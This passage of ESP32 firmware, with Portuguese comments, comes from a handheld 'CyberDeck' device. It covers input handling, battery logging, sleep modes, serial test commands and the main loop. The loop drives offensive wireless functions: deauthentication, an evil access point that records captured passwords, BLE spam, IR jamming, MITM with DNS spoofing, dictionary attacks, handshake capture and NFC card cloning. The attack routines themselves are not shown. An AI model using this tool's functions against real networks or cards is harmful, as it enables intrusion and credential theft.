      if (!realcou) { realcou = true; latToqueAquis = micros() - tEnt; }
    }
    delay(1);
  }
  int id = apertado; if (id < 0) return;
  if (n < 10) { destaca(-1); return; }                 // esbarrao
  Serial.printf("toque %d,%d botao %d amostras %d\n", x, y, id, n);
  apertado = -1; uint32_t tExec = micros(); executa(id); latExec = micros() - tExec;
}
// ---------- botoes fisicos: NEXT (IO41) anda o foco, OK (IO40) dispara o item
static void botaoNext() {
  if (botoes.empty()) return;
  if (!usouBotao) { usouBotao = true; foco = 0; redesenha(TUDO); return; }
  usouBotao = true; foco = (foco + 1) % (int)botoes.size(); redesenha(TUDO);
}
static void botaoOk() {
  if (atual == JOGO_MILHAO && !usouBotao) { usouBotao = true; if (mil::T) mil::T->novoFoco = true; redesenha(TUDO); return; }   // 1o aperto so mostra onde o foco esta
  usouBotao = true; if (botoes.empty() || (atual == JOGO_21 && bjOcupado())) return;   // so sobraria o "voltar" para apertar
  if (foco < 0 || foco >= (int)botoes.size()) foco = 0;
  int id = botoes[foco].id; destaca(id); apertado = -1; navegandoFisico = true; executa(id); navegandoFisico = false;
}
static void cuidaBotoes() {                              // pull-up interno: apertado = LOW
  static bool ini = false;
  if (!ini) { pinMode(41, INPUT_PULLUP); pinMode(40, INPUT_PULLUP); ini = true; }
  static bool antN = true, antO = true; static uint32_t tN = 0, tO = 0;
  uint32_t ms = millis(); bool n = digitalRead(41), o = digitalRead(40);
  if (n != antN && ms - tN > 30) { tN = ms; antN = n; if (!n) { uint32_t t = micros(); botaoNext(); latBotao = micros() - t; } }   // borda de descida = aperto
  if (o != antO && ms - tO > 30) { tO = ms; antO = o; if (!o) { uint32_t t = micros(); botaoOk(); latBotao = micros() - t; } }
}
// ---------- medidor de autonomia: leve, a cada 5 min. NVS guarda recorde (sem pendrive);
// CSV no pendrive so quando presente, pra analisar no PC depois.
static void logPendrive() {                                // grava uma linha agora, via sessao USB (igual NFC/IR)
  bool dorme = descansando; if (dorme) setCpuFrequencyMhz(240);   // USB host nao gosta de 80 MHz
  uint32_t s = millis() / 1000;
  const char *e = penIniciaSessao();                       // sobe o USB host, espera enumerar e monta (faltava isto)
  if (e) csvDiag = 400;                                    // sessao/USB nao iniciou
  else {
    int d;
    if (!usbPrepara()) d = 100 + usbUltimoErro();
    else if (!usbGarantePasta("/cyberdeck/bateria")) d = 200 + usbUltimoErro();
    else {
      char l[80]; int n = snprintf(l, sizeof l, "%u,%lu,%u,%d,%d\n", (unsigned)ciclos, (unsigned long)s, (unsigned)ESP.getFreeHeap(), bateriaMv(), bateriaPct());
      d = (n > 0 && usbAnexa("/cyberdeck/bateria/log.csv", l, n)) ? 0 : 300 + usbUltimoErro();
    }
    if (!milPoe()) Serial.printf("milhao: arquivo nao gravado (%d)\n", usbUltimoErro());   // espetou o pendrive: o jogo ja vai para ele
    penTerminaSessao(nullptr);                             // derruba o USB e devolve os pinos ao toque/tela
    csvDiag = d;
  }
  if (dorme) setCpuFrequencyMhz(80);
}
static void cuidaAutonomia() {
  uint32_t s = millis() / 1000; static uint32_t ultSalvo = 0;
  bool hora = !ultSalvo || s - ultSalvo >= 300;              // NVS a cada 5 min
  if (hora) {
    ultSalvo = s;
    Preferences pf; pf.begin("autonomia", false);
    if (batAtivo && !batPendente) { batUltimaS = bateriaDecorrido(); pf.putUChar("v", 2); pf.putULong("base", batBaseS); pf.putULong("ult", batUltimaS); }
    if (s > recordeS) { recordeS = s; pf.putULong("rec", recordeS); } pf.end();
  }
  static bool penAntes = false; bool pen = penLinhas == 1 && atual == INICIO;   // so na tela inicial, pra nao atropelar nada
  bool logar = pen && (hora || !penAntes); penAntes = pen;
  if (logar) logPendrive();
}
// ---------- modo descanso: painel em sono; Modem-sleep em STA ou Light sleep offline
static energia::Estado energiaEstado() {
  energia::Estado e; e.home = atual == INICIO; e.ocioso = ultInteracao && millis() - ultInteracao >= MS_DESCANSO; e.conectado = wifiConectado();
  e.radioExclusivo = procurando || apLigado || wifiAtivo || deauthDireto || snifferLigado || conEstado == CON_CONECTANDO || conQueda ||
    otawifi::iniciandoEstacao || otawifi::estacaoQueda || bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO || spamAtivo ||
    irJammerAtivo || irTvAtivo || irDescAtivo || nfcEmOp();
  e.operacao = mitmEstado != MITM_PARADO || reconRodando() || redeserv::op.ativa() || redehttp::op.ativa() || redemon::op.ativa() || dicEstado == DIC_TESTANDO;
  portENTER_CRITICAL(&hsMux); bool hsPend = hsFilaN > 0; portEXIT_CRITICAL(&hsMux);
  e.gravacao = hsPend || mitmResumoPend || reconSalvarPend || redeserv::salvarPend || redehttp::salvarPend || redemon::salvarPend;
  e.usb = pendrive::ativo(); e.ota = otawifi::estado == otawifi::RECEBENDO || (otawifi::ativo() && !otawifi::modoEstacao);
  return e;
}
static bool entradaBloqueada() {
  if (!entradaAteSoltar) return false;
  bool ocupado = digitalRead(40) == LOW || digitalRead(41) == LOW || toque::dedo(); toque::prepara();
  if (!ocupado) entradaAteSoltar = false;
  return true;
}
static void acorda() {
  if (!descansando) return;
  bool restauraWifi = descansoWifiEconomia;
  descansando = descansoConectado = descansoWifiEconomia = false; setCpuFrequencyMhz(240);
  if (restauraWifi && wifiConectado()) esp_wifi_set_ps(WIFI_PS_NONE);
  tela::acorda(); entradaAteSoltar = true; ultInteracao = millis(); redesenha(TUDO);
}
static void entraDescanso(const energia::Estado &e) {
  if (batAtivo && !batPendente) bateriaCheckpoint();
  descansando = true; descansoConectado = e.conectado; tela::dorme(); setCpuFrequencyMhz(80);
  if (e.conectado) {
    esp_err_t r = esp_wifi_set_ps(WIFI_PS_MIN_MODEM); descansoWifiEconomia = r == ESP_OK;
    if (r != ESP_OK) eventoLog("Energia: Modem-sleep falhou (%d)", (int)r);
    return;
  }
  if (blePronto) return;                         // NimBLE ja iniciado: descansa sem Light sleep
  paraIr(); paraNfc();
  gpio_wakeup_enable(GPIO_NUM_40, GPIO_INTR_LOW_LEVEL); gpio_wakeup_enable(GPIO_NUM_41, GPIO_INTR_LOW_LEVEL);
  esp_err_t r = esp_sleep_enable_gpio_wakeup(); if (r == ESP_OK) r = esp_light_sleep_start();
  esp_sleep_disable_wakeup_source(ESP_SLEEP_WAKEUP_GPIO); gpio_wakeup_disable(GPIO_NUM_40); gpio_wakeup_disable(GPIO_NUM_41);
  if (r != ESP_OK) eventoLog("Energia: Light sleep falhou (%d)", (int)r);
  acorda();
}
static bool podeDesligarPreparado() { return energia::podeDesligar(energiaEstado()); }
static void desligaPreparado() {
  if (!podeDesligarPreparado()) return;
  eventoLog("Energia: desligamento preparado"); bateriaCheckpoint(true);
  dicPara(); paraSpamBle(); paraVarreduraBle(); paraIr(); paraNfc(); penTerminaSessao(nullptr);
  otawifi::para(); esp_wifi_set_ps(WIFI_PS_NONE); WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
  conEstado = CON_PARADO; conQueda = false; conProx = 0; conIp[0] = 0;
  if (blePronto) { BLE.end(true); blePronto = false; }
  tela::dorme(); esp_deep_sleep_start();
}
static void cuidaEnergia() {
  static bool ini = false; if (!ini) { pinMode(40, INPUT_PULLUP); pinMode(41, INPUT_PULLUP); ini = true; }
  if (!ultInteracao) ultInteracao = millis();
  bool botao = digitalRead(40) == LOW || digitalRead(41) == LOW, toca = toque::dedo(); toque::prepara();
  if (descansando) { if (botao || toca) acorda(); return; }
  if (botao || toca || atual != INICIO) { ultInteracao = millis(); return; }
  energia::Estado e = energiaEstado(); if (energia::podeDescansar(e)) entraDescanso(e);
}
// ---------- testes pelo cabo: "FOTO", "BOTAO n", "APERTA n", "DEMO", "SD", "EVENTOS"
static void comando(const char *s) {
  int n;
  if (!strcmp(s, "FOTO")) {
    Serial.println("FOTO 320 240"); Serial.flush(); Serial.updateBaudRate(460800); delay(150);
    Serial.write((uint8_t *)fb, LARG * ALT * 2); Serial.flush(); delay(50); Serial.updateBaudRate(115200);
  } else if (!strcmp(s, "BAT")) {   // forca uma gravacao de log e imprime o diagnostico
    logPendrive();
    Serial.printf("BAT pen=%d csv=%d err=%d up=%lu rec=%lu ciclos=%lu bat_mv=%d\n",
                  penLinhas, csvDiag, usbUltimoErro(), (unsigned long)(millis() / 1000),
                  (unsigned long)recordeS, (unsigned long)ciclos, bateriaMv());
  } else if (sscanf(s, "BOTAO %d", &n) == 1) { bool ha = false; for (auto &b : botoes) ha |= b.id == n; if (ha) executa(n); Serial.println(ha ? "ok" : "sem botao"); }
  else if (sscanf(s, "APERTA %d", &n) == 1) { uint32_t t = micros(); destaca(n); Serial.printf("ok %lu us\n", micros() - t); }
  else if (!strcmp(s, "EVENTOS")) {
    EventoAp copia[MAX_EVENTOS_AP]; uint8_t qtd;
    portENTER_CRITICAL(&eventosMux); qtd = eventoQtd;
    for (uint8_t i = 0; i < qtd; i++) copia[i] = eventosAp[(eventoPos + MAX_EVENTOS_AP - qtd + i) % MAX_EVENTOS_AP];
    portEXIT_CRITICAL(&eventosMux); Serial.printf("eventos AP %u\n", (unsigned)qtd);
    for (uint8_t i = 0; i < qtd; i++) {
      const EventoAp &e = copia[i];
      if (e.conectou == 2) { Serial.printf("%lu senha capturada\n", (unsigned long)e.ms); continue; }
      Serial.printf("%lu %s %02X:%02X:%02X:%02X:%02X:%02X\n", (unsigned long)e.ms, e.conectou ? "conectou" : "desconectou", e.mac[0], e.mac[1], e.mac[2], e.mac[3], e.mac[4], e.mac[5]);
    }
  }
  else if (!strcmp(s, "BLESCAN")) { paraSpamBle(); if (apLigado) paraAp(); atual = BT_SCAN; pagina = 0; reiniciaBle(); redesenha(TUDO); Serial.println("ok"); }
  else if (!strcmp(s, "BLEDBG")) { bleDbg = !bleDbg; Serial.printf("bledbg %d\n", bleDbg ? 1 : 0); }
  else if (!strncmp(s, "BLEP ", 5)) {
    int at, iv, wd, du;
    if (sscanf(s, "BLEP %d %d %d %d", &at, &iv, &wd, &du) == 4) {
      bleAtivo = at; bleIntMs = constrain(iv, 4, 10240); bleJanMs = constrain(wd, 4, (int)bleIntMs); bleDuracao = du < 1000 || du > 60000 ? 10000 : du;
      Serial.printf("blep ativo=%d int=%ums jan=%ums dur=%ums\n", at, (unsigned)bleIntMs, (unsigned)bleJanMs, (unsigned)bleDuracao);
    } else Serial.println("uso: BLEP ativo intervalo_ms janela_ms duracao_ms");
  }
  else if (!strcmp(s, "BLEADDR 0")) Serial.printf("addr publico %s\n", BLE.setOwnAddressType(BTAddress::Public).toString());
  else if (!strcmp(s, "BLEADDR 1")) Serial.printf("addr aleatorio %s\n", BLE.setOwnAddressType(BTAddress::Random).toString());
  else if (!strcmp(s, "BLE")) {
    Serial.printf("ble %u dispositivos\n", (unsigned)bleQtd);
    for (uint8_t i = 0; i < bleQtd; i++) { const DispBle &b = bleDisp[i];
      Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X %d %c 0x%04X %s\n", b.mac[5], b.mac[4], b.mac[3], b.mac[2], b.mac[1], b.mac[0], b.sinal, b.conectavel ? 'C' : 'B', b.fabricante, b.nome[0] ? b.nome : "-"); }
  }
  else if (!strcmp(s, "NFC")) diagNfc();
  else if (!strcmp(s, "NFCDEMO")) {                   // cartao inventado para conferir telas e o clone sem cartao
    if (!nfcQtd) {
      NfcGuardado &g = nfcGuardados[nfcPos]; memset(&g, 0, sizeof g);
      g.c.uidN = 4; g.c.uid[0] = 0xDE; g.c.uid[1] = 0xAD; g.c.uid[2] = 0xBE; g.c.uid[3] = 0xEF; g.c.sak = 0x08; g.c.atqa = 0x0004;
      g.blocos = 64; g.setoresTotal = 16; g.setoresOk = 16; g.quando = millis();
      g.dump = (uint8_t *)ps_malloc(1024); if (g.dump) memset(g.dump, 0xFF, 1024);
      static const uint8_t TR[4] = {0xFF, 0x07, 0x80, 0x69};
      for (int k = 0; k < 16; k++) { memset(g.chave[k], 0xFF, 6); if (g.dump) memcpy(g.dump + k * 64 + 48 + 6, TR, 4); }
      nfcPos = (nfcPos + 1) % NFC_MAX_GUARDADOS; nfcQtd++;
    }
    atual = NFC; pagina = 0; tqx = -1; redesenha(TUDO); Serial.println("ok");
  }
  else if (!strcmp(s, "NFCEST")) Serial.printf("nfc ok=%d modo=%d sub=%d status=%d rn=%u falhas=%u ocioso=%d setor=%u cand=%u bloco=%u\n", nfcOk, nfcModo, nfcSub, nfcStatus, nfcRN, nfcFalhas, nfcOcioso, nfcSetor, nfcCand, nfcBloco);
  else if (!strcmp(s, "NFCFIM")) { nfcResultado(true, true, "Clone Gen1a completo", "Clone Gen1a: UID, chaves e dados copiados e conferidos (64 blocos)."); }
  else if (!strcmp(s, "SD")) {
    pinMode(10, OUTPUT); digitalWrite(10, HIGH); SPI.begin(12, 13, 11, 10);
    uint8_t drv = sdcard_init(10, &SPI, 400000);
    if (drv == 0xFF) Serial.println("SD: falha SPI; cartao nao detectado");
    else {
      uint64_t bytes = (uint64_t)sdcard_num_sectors(drv) * sdcard_sector_size(drv);
      bool montou = sdcard_mount(drv, "/sd", 5, false);
      Serial.printf("SD SPI ok, tipo %d, %llu MB, FAT %s\n", (int)sdcard_type(drv), (unsigned long long)(bytes / 1048576), montou ? "ok" : "falhou");
      if (montou) sdcard_unmount(drv);
      sdcard_uninit(drv);
    }
  }
  else if (!strcmp(s, "MEDE")) {                       // tempos em microssegundos
    auto tempo = [](auto f) { uint32_t t = micros(); f(); return micros() - t; };
    uint32_t cheia = tempo([] { envia(TUDO, true); }), monta = tempo([] { desenha(); }), quadro = 0, pior = 0, p0 = enviados; Ret r = atual == WIFI ? RADAR : TOPO;
    for (int i = 0; i < 40; i++) { delay(33); uint32_t q = tempo([&] { redesenha(r); }); quadro += q; pior = max(pior, q); }
    Serial.printf("tela inteira %lu | montar %lu | animacao media %lu pior %lu, %lu pontos por quadro\n", cheia, monta, quadro / 40, pior, (enviados - p0) / 40);
  } else if (!strcmp(s, "TROCA")) {                    // tempo de cada troca de tela
    for (Tela q : {NFC, IR, AJUSTES, INICIO}) { atual = q; uint32_t u = micros(); redesenha(TUDO); Serial.printf("tela %d: %lu us\n", q, micros() - u); }
  } else if (!strcmp(s, "CONFERE")) {                  // le a tela de volta e compara
    int ruim = 0, tot = 0; for (int y = 0; y < ALT; y += 3) for (int x = y % 7; x < LARG; x += 7) { tot++; ruim += tela::lePixel(x, y) != sombra[y * LARG + x]; } Serial.printf("conferidos %d, errados %d\n", tot, ruim);
  } else if (!strcmp(s, "RADAR")) { if (apLigado) paraAp(); atual = WIFI; procurando = true; redesenha(TUDO); Serial.println("ok"); }
  else if (!strcmp(s, "DEMO")) {                       // nomes inventados, com casos dificeis
    demo = true; procurando = false; pagina = 0;
    redes = {{"Casa", -41, true}, {"Rede de visitantes do 2º andar (não use)", -58, false}, {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", -66, true}, {"São João ção", -74, true}, {"カフェ", -88, false}, {"i", -90, true}};
    for (uint8_t i = 0; i < redes.size(); i++) { redes[i].canal = i % 11 + 1; redes[i].bssid[5] = i + 1; }
    redesenha(TUDO); Serial.println("ok");
  }
}
static void cuidaRedes() {
  if (!procurando) return;
  int r = WiFi.scanComplete(); if (r == WIFI_SCAN_RUNNING) return;
  procurando = false; falhou = r < 0; redes.clear();
  for (int i = 0; i < r; i++) {
    String nome = WiFi.SSID(i); if (!nome.length()) continue; bool rep = false; int sinal = WiFi.RSSI(i);
    const wifi_ap_record_t *rec = (const wifi_ap_record_t *)WiFi.getScanInfoByIndex(i);
    int auth = rec ? (int)rec->authmode : (int)WiFi.encryptionType(i);
    bool wps = rec ? (rec->wps != 0) : false;
    bool fechada = auth != WIFI_AUTH_OPEN; uint8_t seg = segPorAuth(auth, fechada);
    for (auto &q : redes) if (q.nome == nome) {
      if (sinal > q.sinal) { q.sinal = sinal; memcpy(q.bssid, WiFi.BSSID(i), 6); q.canal = WiFi.channel(i); q.seg = seg; q.fechada = fechada; }
      q.wps = q.wps || wps; rep = true;
    }
    if (!rep) { Rede q; q.nome = nome; q.sinal = sinal; q.fechada = fechada; q.seg = seg; q.wps = wps; memcpy(q.bssid, WiFi.BSSID(i), 6); q.canal = WiFi.channel(i); redes.push_back(q); }
  }
  WiFi.scanDelete(); std::sort(redes.begin(), redes.end(), [](const Rede &a, const Rede &b) { return a.sinal > b.sinal; });
  pagina = 0; eventoLog("scan: %d redes em %lu ms", (int)redes.size(), (unsigned long)(millis() - redesIni)); if (atual == WIFI || atual == WIFI_SALVAS) redesenha(TUDO); else if (atual == INICIO) redesenha({0, 0, 144, 240});
}
static void cuidaNfc() {
  if (!nfcOk || (nfcModo == NM_PARADO && nfcOcioso)) return;
  nfcTrata(millis());
}
static void anima() {
  static uint32_t ult = 0, seg = 0; uint32_t m = millis(), d = m - ult;
  if (atual == JOGO_21) { if (m - bjPasso >= BJ_RITMO && bj::passo(bjJogo)) bjMostra(); return; }
  if (atual == EVIL_AP && apMudou) { apMudou = false; redesenha(TUDO); }
  else if (atual == WIFI && procurando && d >= 33) redesenha(RADAR);
  else if (atual == BT_SCAN && bleEstado == BLE_VARRANDO && d >= 33) redesenha(RADAR);
  else if ((atual == NFC_ESCANEA || atual == NFC_ALVO) && nfcOk && (nfcModo == NM_LENDO || nfcModo == NM_GRAVANDO) && d >= 100) redesenha(NFC_PROG);
  else if (atual == NFC_UID && nfcOk && nfcModo == NM_UID && nfcSub >= C_MAGIA && nfcSub <= C_MVERIF_R && d >= 100) redesenha(NFC_PROG);
  else if (atual == NFC_UID && nfcOk && nfcModo == NM_UID && d >= 80) redesenha({90, 44, 150, 70});
  else if ((atual == NFC_ESCANEA || atual == NFC_ALVO) && nfcOk && d >= 80) redesenha({90, 44, 150, 70});
  else if (atual == NFC && nfcOk && !nfcQtd && d >= 120) redesenha({90, 52, 150, 70});
  else if (atual == EVIL_AP && apSujo) { apSujo = false; redesenha({0, 46, 320, 194}); }
  else if (atual == EVIL_AP && apLigado && m - apAnimInicio < 1400 && d >= 80) redesenha({0, 148, 320, 16});
  else if (atual == EVIL_AP && m / 1000 != seg) { seg = m / 1000; redesenha({0, 108, 320, 58}); }
  else if (atual == AJUSTES && m / 1000 != seg) { seg = m / 1000; redesenha({0, 146, 320, 26}); }
  else if (atual == BATERIA && m / 1000 != seg) { seg = m / 1000; redesenha(CORPO); }
  else if (atual == MONITOR && otawifi::iniciandoEstacao && d >= 1000) redesenha(CORPO);
  else if (atual == EVENTOS && !eventosPausado && eventosBuffer.ultimo != eventosUltDesenho && d >= 250) redesenha(CORPO);
  else if (atual == OTA_WIFI && d >= 150) redesenha({0, 46, 320, 194});   // progresso / faixa do OTA
  else if (atual == INICIO && d >= 1000) redesenha({0, 0, 144, 240});
  else return;
  ult = m;
}
void setup() {
  iniciaSerial(); delay(200); eventoLog("sistema: CyberDeck %s iniciado", VERSAO); WiFi.onEvent(eventoWifi); calCarrega();
  bool batRetomadaIntencional = false;
  { Preferences pf; pf.begin("autonomia", false); recordeS = pf.getULong("rec", 0);
    uint8_t formato = pf.getUChar("v", 1); uint32_t ultimo = pf.getULong("ult", 0), inicioLegado = pf.getULong("ini", 0);
    batAtivo = pf.getBool("cal", false); batRetomadaIntencional = formato >= 2 && pf.getBool("off", false);
    batInicioS = millis() / 1000; batRtcInicioUs = esp_rtc_get_time_us();
    bat::Boot boot = bat::retomada(batAtivo, formato, batRetomadaIntencional, ultimo, inicioLegado,
                                   pf.getULong("base", 0), pf.getBool("pen", false), pf.getULong64("rtc", 0), batRtcInicioUs);
    batBaseS = boot.baseS; batUltimaS = boot.ultimaS; batPendente = boot.pendente;
    if (pf.getBytes("hist", &batCal, sizeof batCal) != sizeof batCal) batCal = {};
    batMediaS = bat::media(batCal); if (batCal.n && !batMediaS) batCal = {};
    ciclos = pf.getULong("ciclos", 0) + 1; pf.putULong("ciclos", ciclos); pf.end(); }   // boots nao sao descargas completas
  if (batRetomadaIntencional || batPendente) bateriaSalva();
  size_t n = LARG * ALT * 2; fb = (uint16_t *)ps_malloc(n); bool rapida = false;
  sombra = (uint16_t *)ps_malloc(n); if (!fb || !sombra) { fb = nullptr; Serial.println("sem memoria"); return; }
  iniciaVidro();                                         // vignette "atras do vidro"
  antesDeAtualizar = [] { dicPara(); paraMitm(); paraSpamBle(); paraIr(); if (atual != NFC && telaNfc(atual)) vai(NFC); else paraNfc(); };
  otawifi::antes = [] { dicPara(); paraMitm(); if (wifiAtaque != WA_NENHUM) paraWifiAtaque(); if (procurando) { procurando = false; WiFi.scanDelete(); } paraSpamBle(); paraIr(); paraNfc(); };
  otawifi::escritaApLiberada = [] { return atual == OTA_WIFI; };
  otawifi::progresso = [] { if (atual == OTA_WIFI) redesenha({0, 46, 320, 194}); };   // mostra KB recebidos ao vivo
  otawifi::atividade = [] { if (descansando) acorda(); };
  otawifi::estacaoMudou = [] {
    if (atual == MONITOR || atual == WIFI_CONECTA) redesenha(TUDO);
    else if (atual == INICIO) redesenha({0, 0, 144, 240});
    else if (fluxoAlvosRede(atual)) redesenha(CORPO);
  };
  otawifi::estadoInfo = [](char *b, size_t c) {        // GET /estado: estado do device por WiFi (sem cabo)
    uint32_t s = millis() / 1000;
    snprintf(b, c, "{\"id\":\"cyberdeck\",\"v\":\"%s\",\"up_s\":%lu,\"rec_s\":%lu,\"ciclos\":%lu,\"pen\":%d,\"csv\":%d,\"bat_mv\":%d,\"bat_pct\":%d,\"bat_media_s\":%lu,\"bat_n\":%u,\"bat_cal\":%d,\"tela\":%d,\"descanso\":%d,\"heap\":%u,\"psram\":%u}",
             VERSAO, (unsigned long)s, (unsigned long)recordeS, (unsigned long)ciclos, penLinhas, csvDiag,
             bateriaMv(), bateriaPct(), (unsigned long)batMediaS, (unsigned)batCal.n, batPendente ? 2 : batAtivo ? 1 : 0,
             (int)atual, descansando ? 1 : 0, (unsigned)ESP.getFreeHeap(), (unsigned)ESP.getFreePsram());
  };
  otawifi::logInfo = [](char *buf, size_t cap, uint32_t offset) -> size_t {
    if (!cap) return 0; mcp::Fatia f{buf, cap - 1, 0, offset, 0}; const char *e = penIniciaSessao();
    if (!e) usbLerBlocos("/cyberdeck/bateria/log.csv", mcp::fatiaBloco, &f);
    penTerminaSessao(nullptr); buf[f.n] = 0; return f.n;
  };
  otawifi::versao = VERSAO;
  otawifi::evento = [](const char *s) { eventoLog("%s", s); };
  otawifi::eventosInfo = [](char *b, size_t cap, uint32_t depois, uint32_t limite) -> size_t { return eventos::json(eventosBuffer, b, cap, depois, limite); };
  otawifi::scanInicia = [] { procuraRedes(); };
  otawifi::scanAtivo = [] { return procurando; };
  otawifi::redesInfo = [](char *b, size_t cap, uint32_t offset, uint32_t limite) -> size_t {
    mcp::RedeInfo pagina[10]; size_t qtd = 0;
    uint64_t fim = min((uint64_t)redes.size(), (uint64_t)offset + limite);
    for (uint64_t i = offset; i < fim; i++) {
      const Rede &r = redes[(size_t)i];
      pagina[qtd++] = {r.nome.c_str(), r.sinal, r.canal, r.bssid, !r.fechada, redeConectada(r.nome.c_str())};
    }
    return mcp::redesJson(b, cap, procurando, offset, (uint32_t)redes.size(), pagina, qtd);
  };
  otawifi::mitmInfo = [](char *b, size_t cap) {
    credstore::Saida o{b, 0, cap, true}; const char *estado = mitmEstado == MITM_ATIVO ? "ativo" : mitmEstado == MITM_RESOLVENDO ? "resolvendo" : "parado";
    credstore::texto(o, "{\"estado\":"); credstore::stringJson(o, estado); credstore::texto(o, ",\"alvo\":"); credstore::stringJson(o, mitmAlvoTxt);
    credstore::texto(o, ",\"dominio\":"); credstore::stringJson(o, mitmDominio); char aux[160];
    snprintf(aux, sizeof aux, ",\"erro\":%d,\"tx\":%lu,\"descartes\":%lu,\"dns\":%lu,\"dns_falsos\":%lu}", mitmErro,
             (unsigned long)mitmEnviados, (unsigned long)mitmDescartados, (unsigned long)mitmDns, (unsigned long)mitmDnsFalsos); credstore::texto(o, aux);
    if (o.ok) b[o.n] = 0;
  };
  outroComando = comando; tela::inicia(); nfcOk = temNfc(); if (nfcOk) nfcDrena(); desenha(); memcpy(sombra, fb, n); envia(TUDO, true);
  Serial.printf("nfc %d, quadro em memoria %s, livre %u\n=== FIM ===\n", nfcOk, rapida ? "interna" : "externa", ESP.getFreeHeap());
}
void loop() {
  ouveAtualizacao(); if (!fb) return;
  if (descansando) {
    if (descansoConectado) { otawifi::cuida(); cuidaConexao(); }
    cuidaEnergia(); if (descansando) { delay(60); return; }
  } else {
    otawifi::cuida(); cuidaRedes(); cuidaConexao(); cuidaBle(); cuidaDeauth(); cuidaWifiAtaque(); cuidaMitm(); cuidaMitmResumo();
    cuidaReconAuto(); cuidaRecon(); cuidaReconSalva(); redeserv::cuida(); redeserv::cuidaSalva(); redehttp::cuida(); redehttp::cuidaSalva();
    redemon::cuida(); redemon::cuidaSalva(); cuidaDicionario(); hsSalvaPendentes(); cuidaPortal(); cuidaIr(); cuidaIrTx(); cuidaSpamBle();
  }
  cuidaAutonomia(); cuidaEnergia(); if (descansando) { delay(60); return; }
  if (entradaBloqueada()) { delay(10); return; }
  cuidaBotoes(); if (atual == CALIBRAR) calCuida(); else trataToque(); cuidaNfc(); cuidaPendrive(); anima(); delay(nfcEmOp() ? 1 : 2);
}
